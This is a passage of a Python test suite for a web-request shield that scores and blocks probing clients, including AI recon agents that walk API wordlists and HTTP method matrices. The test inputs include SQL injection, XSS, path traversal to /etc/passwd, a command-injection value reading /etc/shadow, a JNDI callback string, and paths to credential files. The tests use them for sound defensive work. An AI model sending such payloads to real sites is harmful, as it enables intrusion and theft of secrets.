        visit2 = wsgi_site(s2)
        for i in range(15):
            c2.t += 0.02
            visit2(f"/static/chunk-{i}.js")
        self.assertEqual(s2._tracks["192.0.2.200"].score, 40)

    def test_404s_under_an_ignored_prefix_are_not_enumeration(self):
        s, c = shield(enum_ignore_prefixes=["/api/stock"])
        visit = wsgi_site(s)
        for i in range(60):                       # "is this item in stock?" answered 404 for no
            c.t += 0.5
            self.assertEqual(visit(f"/api/stock/{i}"), 404)
        self.assertEqual(s._tracks["192.0.2.200"].hard, 0)
        for i in range(15):                       # the same shape next to the prefix is still counted
            c.t += 0.5
            visit(f"/api/stock-admin/{i}")
        self.assertEqual(s._tracks["192.0.2.200"].hard, 40)
        with self.assertRaises(ValueError):
            Config(enum_ignore_prefixes=["api"])


class SensitiveNames(unittest.TestCase):
    """Issue 6: a file name is evidence only if the site has no such file."""
    REAL = ("/downloads/employee-handbook.zip", "/files/feedback-2026.zip", "/dl/sandbox-tools.tar",
            "/exports/customer-database.zip", "/docs/notes.old", "/backups/site-backup.tar")

    def test_downloads_the_site_really_serves_are_not_probes(self):
        s, c = shield()
        visit = wsgi_site(s, real=self.REAL)
        for _ in range(3):
            for path in self.REAL:
                c.t += 1
                self.assertEqual(visit(path), 200, path)
        self.assertEqual(s._tracks["192.0.2.200"].score, 0)

    def test_asking_for_a_dump_the_site_does_not_have_is_a_probe(self):
        events = []
        s, c = shield(on_event=events.append)
        visit = wsgi_site(s)
        self.assertEqual(visit("/db-backup.sql"), 404)            # the app answers first...
        self.assertEqual(events[-1]["hits"], ["decoy:sensitive-file-probe"])
        self.assertEqual(visit("/"), 429)                         # ...then it counts: 60 points
        self.assertEqual(visit("/index.php.bak", ip="192.0.2.201"), 404)
        self.assertEqual(visit("/", ip="192.0.2.201"), 429)

    def test_a_dead_link_to_an_ordinary_archive_is_not_a_probe(self):
        s, c = shield()
        visit = wsgi_site(s)
        for path in ["/downloads/employee-handbook.zip", "/files/feedback-2026.zip", "/dl/sandbox-tools.tar"]:
            c.t += 1                               # "db" inside handbook, feedback, sandbox
            self.assertEqual(visit(path), 404)
        self.assertEqual(s._tracks["192.0.2.200"].score, 0)
        for path in ["/mydb.sql", "/db_2026.zip", "/userdb-export.tar"]:
            s2, _ = shield()
            wsgi_site(s2)(path)
            self.assertEqual(s2._tracks["192.0.2.200"].score, 60, path)

    def test_dotfiles_and_keys_are_still_scored_on_sight(self):
        for path in ["/.env", "/.git/config", "/.aws/credentials", "/id_rsa", "/wp-config.php.bak", "/server-status"]:
            s, _ = shield()
            d = s.check("203.0.113.70", "GET", path, headers=BROWSER)
            self.assertEqual((d.action, d.hits), ("throttle", ["decoy:sensitive-file-probe"]), path)
        s, _ = shield(mode="monitor")             # served in monitor mode, then a 404: still one probe, not two
        s.check("203.0.113.71", "GET", "/wp-config.php.bak", headers=BROWSER)
        s.observe("203.0.113.71", "/wp-config.php.bak", 404)
        self.assertEqual(s._tracks["203.0.113.71"].score, 60)


class ArtifactProbes(unittest.TestCase):
    """Serialized and bytecode artifacts, as agents went after them in
    NebuSec's ArtexPot honeypots (pickled-backups, shadowed-bytecode): pickles,
    joblib bundles, compiled modules under __pycache__/, and listings of
    /backup/, /debug/ and /static/models/. Off unless switched on; scored only
    when the app answers 404."""
    IP = "203.0.113.180"
    FILES = ["/backup/session_store.pkl", "/exports/celery_result.pickle", "/static/models/churn_model.joblib",
             "/app/__pycache__/views.cpython-312.pyc", "/__pycache__/settings.cpython-311.opt-1.pyc"]
    LISTINGS = ["/backup/", "/backup", "/static/models/", "/static/models", "/backup/2026-11/"]

    def ask(self, s, c, path, status=404, gap=2.0, headers=BROWSER, ip=IP):
        """One request, answered as an adapter would: the app is asked only if it was not stopped."""
        c.t += gap
        d = s.check(ip, "GET", path, headers=headers)
        if not d.stop:
            s.observe(ip, path, status, d.induced)
        return d

    def test_off_by_default(self):
        s, c = shield()
        for path in self.FILES + self.LISTINGS:
            self.ask(s, c, path)
        self.assertEqual(s._tracks[self.IP].score, 0)

    def test_a_missing_pickle_joblib_bundle_or_compiled_module_is_a_hard_signal(self):
        for path in self.FILES:
            events = []
            s, c = shield(artifact_probes=True, on_event=events.append)
            self.ask(s, c, path)
            self.assertEqual(events[-1]["hits"], ["recon:serialized-artifact"], path)
            self.assertEqual((s._tracks[self.IP].score, s._tracks[self.IP].soft_points), (60, 0), path)
            self.assertEqual(self.ask(s, c, "/").action, "throttle", path)

    def test_a_missing_listing_is_a_hard_signal(self):
        for path in self.LISTINGS:
            events = []
            s, c = shield(artifact_probes=True, on_event=events.append)
            self.ask(s, c, path)
            self.assertEqual(events[-1]["hits"], ["recon:artifact-listing"], path)
            self.assertEqual((s._tracks[self.IP].score, s._tracks[self.IP].soft_points), (40, 0), path)
        events = []                                   # /debug is a recon path as well
        s, c = shield(artifact_probes=True, on_event=events.append)
        self.ask(s, c, "/debug/")
        self.assertEqual(sorted(events[-1]["hits"]), ["recon:artifact-listing", "recon:probe-404"])
        self.assertEqual(s._tracks[self.IP].score, 65)

    def test_the_walk_robots_txt_invites_is_stopped_by_its_second_find(self):
        # pickled-backups' robots.txt disallows /backup/, /debug/ and /static/models/; an agent reads it and asks.
        s, c = shield(artifact_probes=True)
        self.assertEqual(self.ask(s, c, "/robots.txt", status=200).action, "pass")
        self.assertEqual(self.ask(s, c, "/backup/").action, "pass")                     # 40
        self.assertEqual(self.ask(s, c, "/backup/session_store.pkl").action, "pass")    # and 60
        self.assertEqual(self.ask(s, c, "/static/models/").action, "throttle")          # the app is not asked
        s, c = shield(artifact_probes=True)
        self.ask(s, c, "/robots.txt", status=200)
        self.ask(s, c, "/backup/")                                                       # 40
        self.ask(s, c, "/debug/")                                                        # 40, and 25 as a recon path
        self.assertEqual(self.ask(s, c, "/static/models/").action, "block")
        self.assertIn(self.IP, s.blocklist())

    def test_only_a_404_counts(self):
        for status in (200, 204, 206, 301, 302, 304, 401, 403, 405, 410, 500, 503):
            s, c = shield(artifact_probes=True)
            for path in self.FILES + self.LISTINGS:
                self.ask(s, c, path, status=status)
            self.assertEqual(s._tracks[self.IP].score, 0, status)

    def test_lookalikes_are_not_artifacts(self):
        s, c = shield(artifact_probes=True)
        for path in ["/x.pyc", "/__pycache__/sub/x.pyc", "/a.pkl.gz", "/pkl", "/models.pkl/", "/pickle",
                     "/backup/crontab.txt", "/backup/2026-11", "/backups/", "/app/backup/", "/static/model/",
                     "/static/models/chair.glb", "/joblib/"]:
            self.ask(s, c, path)
        self.assertEqual(s._tracks[self.IP].score, 0)

    def test_a_site_that_serves_them_opts_out_by_prefix(self):
        s, c = shield(artifact_probes=True, artifact_ignore_prefixes=["/static/models", "/ml/"])
        for path in ["/static/models/", "/static/models", "/static/models/churn_model.joblib", "/static/models/v2/",
                     "/ml/model.pkl", "/ml/__pycache__/train.cpython-312.pyc"]:
            self.ask(s, c, path)
        self.assertEqual(s._tracks[self.IP].score, 0)
        self.ask(s, c, "/static/models-old/churn_model.joblib")       # whole segments: not under /static/models
        self.assertEqual(s._tracks[self.IP].score, 60)

    def test_monitor_mode_counts_every_hit_and_stops_nothing(self):
        s, c = shield(mode="monitor", artifact_probes=True)
        for _ in range(2):
            self.assertFalse(self.ask(s, c, "/backup/session_store.pkl").stop)
        self.assertIn(self.IP, s.blocklist())                            # 60 + 60: what enforce mode would block

    def test_a_page_that_makes_a_browser_ask_gets_no_one_scored(self):
        s, c = shield(artifact_probes=True)
        forced = dict(BROWSER, **{"Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "no-cors", "Sec-Fetch-Dest": "image"})
        for path in self.FILES + self.LISTINGS:
            self.assertEqual(self.ask(s, c, path, headers=forced).action, "pass", path)
        self.assertEqual(unscored(s, self.IP), 0.0)

    def test_config(self):
        for bad in ("/static/models", ["/"], ["static/models"]):
            with self.assertRaises(ValueError, msg=repr(bad)):
                Config(artifact_ignore_prefixes=bad)


class EventBudget(unittest.TestCase):
    """One client cannot fill the log: the events that can come with every
    request it sends are capped per address per half-life (event_budget), and
    the first after the cap says how many were held back."""

    def run_events(self, mode, headers, path="/.env", n=1000, **kw):
        events = []
        s, c = shield(mode=mode, on_event=events.append, **kw)
        for i in range(n):
            c.t += 0.05
            s.check("198.51.100.250", "GET", path, headers=dict(headers, Host="shop.example"))
        return s, c, events

    def test_a_blocked_client_in_monitor_mode(self):
        s, c, events = self.run_events("monitor", {"User-Agent": "sqlmap/1.8"})
        self.assertEqual([e["action"] for e in events], ["block"] + ["blocked"] * 100)
        c.t += 600
        s.check("198.51.100.250", "GET", "/.env", headers={"User-Agent": "sqlmap/1.8"})
        self.assertEqual((events[-1]["action"], events[-1]["held"]), ("blocked", 899))

    def test_refused_requests(self):
        _, _, events = self.run_events("enforce", CROSS_SITE_IMAGE)
        self.assertEqual(len(events), 100)
        self.assertEqual({e["action"] for e in events}, {"refuse"})

    def test_blocks_are_always_logged_and_zero_is_no_limit(self):
        _, _, events = self.run_events("monitor", {"User-Agent": "sqlmap/1.8"}, event_budget=0)
        self.assertEqual(len(events), 1000)
        with self.assertRaises(ValueError):
            Config(event_budget=-1)


class OwnScripts(unittest.TestCase):
    """A page of widgets each refreshing every couple of seconds: the site's
    own scripts send more than rate_limit allows a person browsing. They are
    counted apart, against script_rate_limit."""
    FETCH = dict(BROWSER, **{"Sec-Fetch-Site": "same-origin", "Sec-Fetch-Mode": "cors", "Sec-Fetch-Dest": "empty",
                             "Host": "shop.example"})

    def test_a_dashboard_of_twelve_widgets_is_never_stopped(self):
        s, c = shield()
        for i in range(3600):                                  # 360 a minute, for ten minutes
            c.t += 1 / 6
            d = s.check("198.51.100.240", "GET", f"/api/widgets/{i}", "range=5m", self.FETCH)
            self.assertEqual(d.action, "pass", i)

    def test_past_script_rate_limit_it_is_a_flood(self):
        s, c = shield()
        hits = []
        for i in range(1000):
            c.t += 0.05
            hits += s.check("198.51.100.241", "GET", "/api/items", "", self.FETCH).hits
        self.assertIn("behavior:request-flood", hits)
        s, c = shield()
        hits = []
        for i in range(250):                                   # the same headers missing one: counted as any request
            c.t += 0.05
            hits += s.check("198.51.100.242", "GET", "/api/items", "", dict(self.FETCH, **{"Sec-Fetch-Dest": "document"})).hits
        self.assertIn("behavior:request-flood", hits)

    def test_off_counts_them_with_every_other_request(self):
        s, c = shield(script_rate_limit=0)
        hits = []
        for i in range(250):
            c.t += 0.05
            hits += s.check("198.51.100.243", "GET", "/api/items", "", self.FETCH).hits
        self.assertIn("behavior:request-flood", hits)
        with self.assertRaises(ValueError):
            Config(script_rate_limit=-1)


class InducedRequests(unittest.TestCase):
    """Issue 7: a request some page made the visitor's browser send is never
    held against the visitor. Otherwise anyone who can show them an image tag
    can have them blocked."""

    def setUp(self):
        self.canaries = make_canaries("site-secret")

    def test_canary_loaded_by_another_page_does_not_block_the_visitor(self):
        for name, headers in INDUCED.items():
            s, c = shield(canary_paths=self.canaries)
            visit = wsgi_site(s)
            self.assertEqual(visit(self.canaries[0], headers=headers), 403, name)     # that one request is refused
            self.assertEqual(s.blocklist(), {}, name)
            for _ in range(5):                                                         # and the visitor carries on
                c.t += 1
                self.assertEqual(visit("/products", "page=2&id=5"), 200, name)

    def test_refusal_is_reported_and_scores_nothing(self):
        events = []
        s, _ = shield(canary_paths=self.canaries, on_event=events.append)
        d = s.check("192.0.2.210", "GET", self.canaries[0], headers=dict(CROSS_SITE_IMAGE, Host="shop.example"))
        self.assertEqual((d.action, d.stop, d.score, d.hits), ("refuse", True, 0.0, ["decoy:canary-path"]))
        self.assertTrue(d.induced)
        self.assertEqual(events[-1]["action"], "refuse")
        self.assertEqual(s.stats["refused"], 1)
        self.assertEqual((s.stats["blocked"], s.stats["throttled"]), (0, 0))
        self.assertEqual(unscored(s, "192.0.2.210"), 0.0)

    def test_nothing_another_page_forces_is_held_against_the_visitor(self):
        for name, headers in INDUCED.items():
            s, c = shield(canary_paths=self.canaries)
            visit = wsgi_site(s)
            forced = [(self.canaries[1], ""), ("/.env", ""), ("/search", "q=%3Cscript%3Ealert(1)%3C/script%3E"),
                      ("/item", "id=1%27%20UNION%20SELECT%20null--"), ("/db-backup.sql", "")]
            forced += [(p, "") for p in ("/admin", "/wp-login.php", "/phpmyadmin/", "/console", "/actuator/env")]
            forced += [(f"/junk-{i}", "") for i in range(60)]         # sixty dead paths
            forced += [("/", "")] * 600                               # and a flood
            for path, query in forced:
                c.t += 0.01
                self.assertIn(visit(path, query, headers), (200, 403, 404), f"{name}: {path}")
            self.assertEqual(s.blocklist(), {}, name)
            self.assertEqual(unscored(s, "192.0.2.200"), 0.0, name)
            for _ in range(5):
                c.t += 1
                self.assertEqual(visit("/products"), 200, name)

    def test_a_client_that_says_a_page_sent_it_gets_a_budget_not_a_free_pass(self):
        """Sec-Fetch-Site is the client's word. One that claims every request
        came from another site is never scored, but it gets induced_budget
        404s and refusals per induced_window; past that its induced requests
        are refused, so it cannot guess paths or try payloads for ever."""
        for name, headers in (("cross-site", CROSS_SITE_IMAGE), ("foreign Referer", OLD_BROWSER_FOREIGN_REFERER),
                              ("the site's own page", OWN_PAGE_IMAGE)):
            s, c = shield()
            ip = "198.51.100.230"
            answers = []
            for i in range(80):
                c.t += 1
                d = s.check(ip, "GET", f"/guess-{i}", headers=dict(headers, Host="shop.example"))
                answers.append(d.action)
                if not d.stop:
                    s.observe(ip, f"/guess-{i}", 404, d.induced, "", d.method)
            self.assertEqual(answers[:60], ["pass"] * 60, name)
            self.assertEqual(answers[60:], ["refuse"] * 20, name)
            d = s.check(ip, "GET", "/products", headers=dict(headers, Host="shop.example"))
            self.assertEqual((d.action, d.hits), ("refuse", ["behavior:induced-over-budget"]), name)
            self.assertEqual((s.blocklist(), unscored(s, ip)), ({}, 0.0), name)
            c.t += 600                                          # the window ends
            self.assertEqual(s.check(ip, "GET", "/products", headers=dict(headers, Host="shop.example")).action, "pass")
        s, c = shield()
        for i in range(70):                                     # payloads, each refused: misses too
            c.t += 1
            d = s.check("198.51.100.231", "GET", "/item", f"id={i}' UNION SELECT null--",
                        dict(CROSS_SITE_IMAGE, Host="shop.example"))
        self.assertEqual(d.hits, ["payload:sqli", "behavior:induced-over-budget"])
        self.assertEqual(s.blocklist(), {})

    def test_the_budgets_for_the_sites_own_pages_and_for_other_sites_are_apart(self):
        """A page elsewhere full of dead links to this site spends the budget
        for requests other sites start; the site's own pages still load their
        images, and the visitor's own browsing is never touched."""
        s, c = shield()
        ip = "198.51.100.232"
        for i in range(120):
            c.t += 0.05
            d = s.check(ip, "GET", f"/dead-{i}.png", headers=dict(CROSS_SITE_IMAGE, Host="shop.example"))
            if not d.stop:
                s.observe(ip, f"/dead-{i}.png", 404, d.induced, "", d.method)
        self.assertEqual(s.check(ip, "GET", "/logo.png", headers=dict(CROSS_SITE_IMAGE, Host="shop.example")).action,
                         "refuse")
        self.assertEqual(s.check(ip, "GET", "/logo.png", headers=dict(OWN_PAGE_IMAGE, Host="shop.example")).action,
                         "pass")
        self.assertEqual(s.check(ip, "GET", "/products", headers=dict(DIRECT["typed"], Host="shop.example")).action,
                         "pass")

    def test_twenty_times_the_budget_in_all(self):
        s, c = shield(induced_budget=5)
        actions = []
        for i in range(105):
            c.t += 0.1
            actions.append(s.check("198.51.100.233", "GET", "/", headers=dict(CROSS_SITE_IMAGE, Host="shop.example")).action)
        self.assertEqual(actions, ["pass"] * 100 + ["refuse"] * 5)
        s, c = shield(induced_budget=0)                          # off
        for i in range(200):
            c.t += 0.1
            self.assertEqual(s.check("198.51.100.234", "GET", f"/x{i}", headers=dict(CROSS_SITE_IMAGE, Host="shop.example")
                                     ).action, "pass")
        with self.assertRaises(ValueError):
            Config(induced_budget=-1)
        with self.assertRaises(ValueError):
            Config(induced_window=0)

    def test_referer_carrying_a_callback_marker_does_not_block_the_visitor(self):
        s, c = shield()
        visit = wsgi_site(s)
        evil = dict(CROSS_SITE_IMAGE, Referer="https://forum.example/?x=${jndi:ldap://c9abc.oast.fun/a}")
        self.assertEqual(visit("/", headers=evil), 403)
        self.assertEqual(visit("/"), 200)
        self.assertEqual(s.blocklist(), {})

    def test_a_forged_marker_gets_no_attack_request_through(self):
        s, c = shield(canary_paths=self.canaries)
        visit = wsgi_site(s)
        attacks = [("/item", "id=1%27%20UNION%20SELECT%20null--"), ("/search", "q=%3Csvg%20onload=alert(1)%3E"),
                   ("/view", "file=..%2f..%2f..%2fetc%2fpasswd"), ("/ping", "host=x%3Bcat%20%2Fetc%2Fshadow"),
                   ("/.env", ""), ("/.git/config", ""), (self.canaries[0], "")]
        for name, headers in INDUCED.items():
            for path, query in attacks * 3:
                c.t += 0.2
                self.assertEqual(visit(path, query, headers), 403, f"{name}: {path}?{query}")
            self.assertEqual(visit("/", headers=dict(headers, **{"User-Agent": "sqlmap/1.9"})), 403, name)

    def test_the_visitors_own_requests_are_scored_as_before(self):
        for name, headers in DIRECT.items():
            s, c = shield(canary_paths=self.canaries)
            visit = wsgi_site(s)
            self.assertEqual(visit("/item", "id=1%27%20UNION%20SELECT%20null--", headers), 429, name)
            self.assertEqual(visit(self.canaries[0], headers=headers), 403, name)
            self.assertIn("192.0.2.200", s.blocklist(), name)
            self.assertEqual(visit("/"), 403, name)
        s, c = shield()
        visit = wsgi_site(s)
        for i in range(15):                       # and their 404s still count
            c.t += 1
            visit(f"/guess-{i}", headers=DIRECT["typed"])
        self.assertEqual(s._tracks["192.0.2.200"].score, 40)

    def test_scoring_induced_requests_can_be_switched_back_on(self):
        s, _ = shield(canary_paths=self.canaries, score_induced=True)
        visit = wsgi_site(s)
        self.assertEqual(visit(self.canaries[0], headers=CROSS_SITE_IMAGE), 403)
        self.assertIn("192.0.2.200", s.blocklist())

    def test_a_blocked_address_stays_blocked_whatever_it_claims(self):
        s, _ = shield()
        visit = wsgi_site(s)
        self.assertEqual(visit("/", headers={"User-Agent": "sqlmap/1.9"}), 403)
        for name, headers in INDUCED.items():
            self.assertEqual(visit("/", headers=headers), 403, name)

    def test_asgi_passes_the_context_through(self):
        async def app(scope, receive, send):
            await send({"type": "http.response.start", "status": 404, "headers": []})
            await send({"type": "http.response.body", "body": b""})

        s, _ = shield(canary_paths=self.canaries)
        wrapped = ShieldASGI(app, s)

        async def call(path, extra=()):
            sent = []
            scope = {"type": "http", "method": "GET", "path": path, "query_string": b"",
                     "client": ("192.0.2.220", 5555),
                     "headers": [(b"host", b"shop.example"), (b"user-agent", CHROME.encode()),
                                 (b"accept-language", b"en")] + list(extra)}

            async def send(m):
                sent.append(m)

            await wrapped(scope, None, send)
            return sent[0]["status"]

        embedded = [(b"sec-fetch-site", b"cross-site"), (b"sec-fetch-dest", b"image")]
        self.assertEqual(asyncio.run(call(self.canaries[0], embedded)), 403)
        for i in range(40):
            self.assertEqual(asyncio.run(call(f"/junk-{i}", embedded)), 404)
        self.assertEqual(s.blocklist(), {})
        self.assertEqual(unscored(s, "192.0.2.220"), 0.0)


class MonitorMode(unittest.TestCase):
    """Issue 13: monitor mode has to report what enforce mode would do."""

    def test_a_client_never_told_to_wait_is_not_ignoring_the_wait(self):
        events = []
        s, c = shield(mode="monitor", on_event=events.append)
        self.assertEqual(s.check("192.0.2.230", "GET", "/.env", headers=BROWSER).action, "throttle")
        for _ in range(40):                       # it got a normal answer, so it keeps browsing
            c.t += 1
            d = s.check("192.0.2.230", "GET", "/", headers=BROWSER)
            self.assertEqual((d.action, d.stop), ("throttle", False))
        self.assertEqual(s.blocklist(), {})
        self.assertNotIn("behavior:ignored-retry-after", [h for e in events for h in e["hits"]])
        c.t += 600                                # and the score decays as it would have
        self.assertEqual(s.check("192.0.2.230", "GET", "/", headers=BROWSER).action, "pass")

    def test_enforce_mode_still_escalates_a_client_that_ignores_the_wait(self):
        s, c = shield()
        s.check("192.0.2.231", "GET", "/.env", headers=BROWSER)
        for _ in range(12):
            c.t += 1
            d = s.check("192.0.2.231", "GET", "/", headers=BROWSER)
        self.assertEqual(d.action, "block")

    def test_a_would_be_blocked_address_is_still_reported(self):
        events = []
        s, c = shield(mode="monitor", on_event=events.append)
        s.check("203.0.113.80", "GET", "/", headers={"User-Agent": "sqlmap/1.9"})
        self.assertEqual([e["action"] for e in events], ["block"])
        c.t += 5                                  # it was not stopped, so it carries on
        d = s.check("203.0.113.80", "GET", "/item", "id=1%27%20UNION%20SELECT%20null--", BROWSER)
        self.assertEqual((d.action, d.stop, d.hits), ("block", False, ["blocklist", "payload:sqli"]))
        self.assertEqual((events[-1]["action"], events[-1]["enforced"]), ("blocked", False))
        self.assertEqual(events[-1]["hits"], ["blocklist", "payload:sqli"])
        # Quiet requests are reported too, once per half-life: a person browsing
        # on while "blocked" is how a false positive shows up.
        before = len(events)
        for _ in range(50):
            c.t += 1
            self.assertEqual(s.check("203.0.113.80", "GET", "/", headers=BROWSER).hits, ["blocklist"])
        self.assertEqual(len(events), before + 1)
        self.assertEqual(events[-1]["hits"], ["blocklist"])
        for _ in range(50):                       # a soft signal alone does not make every request an event
            c.t += 1
            s.check("203.0.113.80", "GET", "/", headers={"User-Agent": "python-requests/2.32"})
        self.assertEqual(len(events), before + 1)
        # None of it changes what enforce mode would have done: one block, one hour.
        self.assertEqual((s.stats["blocked"], s._tracks["203.0.113.80"].strikes), (1, 1))
        self.assertEqual(s._tracks["203.0.113.80"].score, 0)
        c.t += 3600
        self.assertEqual(s.check("203.0.113.80", "GET", "/", headers=BROWSER).action, "pass")

    def test_enforce_mode_does_not_report_requests_it_refuses_by_block(self):
        events = []
        s, c = shield(on_event=events.append)
        s.check("203.0.113.81", "GET", "/", headers={"User-Agent": "sqlmap/1.9"})
        d = s.check("203.0.113.81", "GET", "/item", "id=1%27%20UNION%20SELECT%20null--", BROWSER)
        self.assertEqual((d.action, d.hits), ("block", ["blocklist"]))
        self.assertEqual(len(events), 1)


class ArtexWordlist(unittest.TestCase):
    """ARTEX's API recon wordlist (skills/api-recon/wordlists/api.txt): a worker
    must run 50 entries of it before calling a route space exhausted. Many
    different paths from it, all missing here, is that run."""
    IP = "203.0.113.170"
    # From the list, and nothing else: no recon path, dump name or payload.
    PATHS = ["/api/v1/users", "/api/v1/accounts", "/api/v1/teams", "/api/v1/orgs", "/api/v1/roles", "/api/v1/tokens",
             "/api/v1/keys", "/api/v1/secrets", "/api/v1/jobs", "/api/v1/tasks"]

    def walk(self, s, c, paths, status=404, gap=2.0, ip=IP):
        for path in paths:
            c.t += gap
            d = s.check(ip, "GET", path, headers=BROWSER)
            s.observe(ip, path, status if isinstance(status, int) else status(path), d.induced)
        c.t += 1
        return s.check(ip, "GET", "/", headers=BROWSER)

    def test_eight_missing_paths_from_the_list_are_a_hard_signal(self):
        s, c = shield()
        quiet = self.walk(s, c, self.PATHS[:7])
        self.assertEqual((quiet.action, quiet.score), ("pass", 0))
        s, c = shield()
        d = self.walk(s, c, self.PATHS[:8])
        self.assertEqual(d.action, "throttle")
        self.assertGreater(d.score, 55)                    # 60, not capped like a soft signal
        self.assertEqual(s._tracks[self.IP].soft_points, 0)

    def test_paths_the_site_serves_never_count(self):
        for status in (200, 204, 301, 302, 401, 403, 405, 410, 500):
            s, c = shield()
            d = self.walk(s, c, self.PATHS, status=status)
            self.assertEqual((d.action, d.score), ("pass", 0), status)

    def test_each_path_counts_once(self):
        s, c = shield()
        d = self.walk(s, c, self.PATHS[:7] * 6, gap=4)
        self.assertEqual((d.action, d.score), ("pass", 0))

    def test_crawler_paths_and_script_bundles_do_not_count(self):
        s, c = shield()
        ordinary = ["/", "/robots.txt", "/sitemap.xml", "/.well-known/security.txt", "/app.js", "/main.js",
                    "/bundle.js", "/runtime.js", "/vendor.js"]
        d = self.walk(s, c, ordinary + self.PATHS[:7])
        # The security.txt 404 is a recon probe (25) of its own; no 60 for the wordlist.
        self.assertEqual(d.action, "pass")
        self.assertLess(d.score, 30)

    def test_only_paths_missing_inside_the_window_add_up(self):
        s, c = shield()
        self.walk(s, c, self.PATHS[:7])
        c.t += 601
        d = self.walk(s, c, self.PATHS[7:10] + ["/v1/users", "/v1/tokens", "/v1/config", "/v2"])
        self.assertEqual((d.action, d.score), ("pass", 0))
        d = self.walk(s, c, ["/api/v2/users"])
        self.assertEqual(d.action, "throttle")

    def test_routes_that_answer_404_for_missing_items_are_left_alone(self):
        s, c = shield(enum_ignore_prefixes=["/api"])
        d = self.walk(s, c, self.PATHS)
        self.assertEqual((d.action, d.score), ("pass", 0))
        d = self.walk(s, c, ["/v1/users", "/v1/tokens", "/v1/config", "/v1/auth", "/v2", "/v1", "/static", "/assets"])
        self.assertEqual(d.action, "throttle")

    def test_the_threshold_is_configurable(self):
        s, c = shield(wordlist_threshold=3)
        self.assertEqual(self.walk(s, c, self.PATHS[:3]).action, "throttle")
        s, c = shield(wordlist_threshold=0)
        self.assertEqual(self.walk(s, c, self.PATHS).score, 0)
        for bad in ({"wordlist_threshold": -1}, {"wordlist_window": 0}):
            with self.assertRaises(ValueError, msg=bad):
                Config(**bad)

    def test_a_wordlist_run_at_artex_pace_is_blocked(self):
        # The first 60 entries, in the list's order, at the quiet profile's pace
        # (2 a second): only the root exists here.
        s, c = shield()
        actions = []
        for path in signatures.ARTEX_API_WORDLIST[:60]:
            c.t += 0.5
            d = s.check(self.IP, "GET", path, headers=BROWSER)
            actions.append(d.action)
            if not d.stop:
                s.observe(self.IP, path, 200 if path == "/" else 404, d.induced)
        self.assertIn("block", actions)
        self.assertLess(actions.index("block"), 30)


class MethodMatrix(unittest.TestCase):
    """ARTEX's discovery gate (agent/discovery_gate.go) wants an HTTP method
    matrix, GET, POST, PUT, PATCH, DELETE and OPTIONS, run on every route it
    finds. Many methods on one path, most of them turned down, is that run."""
    IP = "203.0.113.180"
    MATRIX = [("GET", 200), ("POST", 405), ("PUT", 405), ("PATCH", 405), ("DELETE", 405), ("OPTIONS", 204)]
    # What a page's script sends for a cross-origin PUT before the PUT itself.
    PREFLIGHT = {"Origin": "https://app.example", "Access-Control-Request-Method": "PUT"}

    def answer(self, s, c, path, answers, gap=0.5, ip=IP, headers=None):
        """Each (method, status) as a request and the app's answer; then a GET
        of / to read the score."""
        for method, status in answers:
            c.t += gap
            d = s.check(ip, method, path, headers=dict(BROWSER, **(headers or {})))
            if not d.stop:
                s.observe(ip, path, status, d.induced, "", d.method)
        c.t += 1
        return s.check(ip, "GET", "/", headers=BROWSER)

    def test_four_methods_turned_down_on_one_path_are_a_hard_signal(self):
        s, c = shield()
        d = self.answer(s, c, "/api/items", self.MATRIX[:4])          # GET answered, three turned down: not yet
        self.assertEqual((d.action, d.score), ("pass", 0))
        d = self.answer(s, c, "/api/items", self.MATRIX[4:])          # DELETE is the fourth turned down
        self.assertEqual(d.action, "pass")                            # 40: not enough on its own to throttle
        self.assertAlmostEqual(d.score, 40, delta=1)
        self.assertEqual(s._tracks[self.IP].soft_points, 0)

    def test_two_routes_throttle_and_three_block(self):
        s, c = shield()
        self.answer(s, c, "/api/items", self.MATRIX)
        self.assertEqual(self.answer(s, c, "/api/users", self.MATRIX).action, "throttle")
        c.t += 130                                                     # waits out its Retry-After, as ARTEX does
        self.assertEqual(self.answer(s, c, "/api/orders", self.MATRIX).action, "block")

    def test_most_means_more_than_half(self):
        s, c = shield()
        # POST opens the watch; PATCH and DELETE are served: two of four turned down.
        half = [("POST", 405), ("PUT", 405), ("PATCH", 200), ("DELETE", 204)]
        self.assertEqual(self.answer(s, c, "/api/items/7", half).score, 0)
        d = self.answer(s, c, "/api/items/7", [("OPTIONS", 405)])     # three of five
        self.assertAlmostEqual(d.score, 40, delta=1)

    def test_rest_clients_are_never_counted(self):
        s, c = shield()
        for item in range(10):
            path = f"/api/items/{item}"
            self.answer(s, c, "/api/items", [("POST", 201), ("GET", 200)])
            # Read, update and delete it; then check that every method now
            # finds nothing, as a contract test does: all four turned down, but
            # each was served here a moment ago.
            d = self.answer(s, c, path, [("GET", 200), ("PUT", 200), ("PATCH", 200), ("DELETE", 204),
                                         ("GET", 404), ("PUT", 404), ("PATCH", 404), ("DELETE", 404), ("HEAD", 404)],
                            gap=0.2)
            self.assertEqual((d.action, d.score), ("pass", 0), item)
        # A route that allows only some methods, used as it allows.
        d = self.answer(s, c, "/api/report", [("GET", 200), ("POST", 202), ("DELETE", 405), ("GET", 200)] * 5)
        self.assertEqual((d.action, d.score), ("pass", 0))

    def test_cors_preflights_never_count(self):
        s, c = shield()
        d = s.check(self.IP, "OPTIONS", "/api/items/7", headers=dict(BROWSER, **self.PREFLIGHT))
        self.assertEqual(d.method, "")
        self.assertEqual(s.check(self.IP, "OPTIONS", "/api/items/7", headers=BROWSER).method, "OPTIONS")
        self.assertEqual(s.check(self.IP, "put", "/api/items/7", headers=BROWSER).method, "PUT")
        # Three methods turned down and a preflight turned down: not four.
        down = [("POST", 405), ("OPTIONS", 405), ("PUT", 405), ("OPTIONS", 405), ("DELETE", 405)]
        s, c = shield()
        d = self.answer(s, c, "/api/items/7", down, headers=self.PREFLIGHT)
        self.assertEqual((d.action, d.score), ("pass", 0))
        # A plain OPTIONS, which ARTEX's matrix sends, is a method like the others.
        d = self.answer(s, c, "/api/items/7", [("OPTIONS", 405)])
        self.assertAlmostEqual(d.score, 40, delta=1)

    def test_methods_outside_the_matrix_and_methods_on_other_paths_do_not_add_up(self):
        s, c = shield()
        d = self.answer(s, c, "/files/report", [("LOCK", 405), ("UNLOCK", 405), ("MKCOL", 405), ("COPY", 405),
                                                ("POST", 405), ("PUT", 405), ("PATCH", 405)])
        self.assertEqual((d.action, d.score), ("pass", 0))
        for i, (method, _) in enumerate(self.MATRIX * 3):
            d = self.answer(s, c, f"/api/thing-{i}", [(method, 405)], gap=3)
        self.assertEqual((d.action, d.score), ("pass", 0))

    def test_404_and_501_turn_a_method_down_too(self):
        # Express and Rails answer 404 to a method a route does not have.
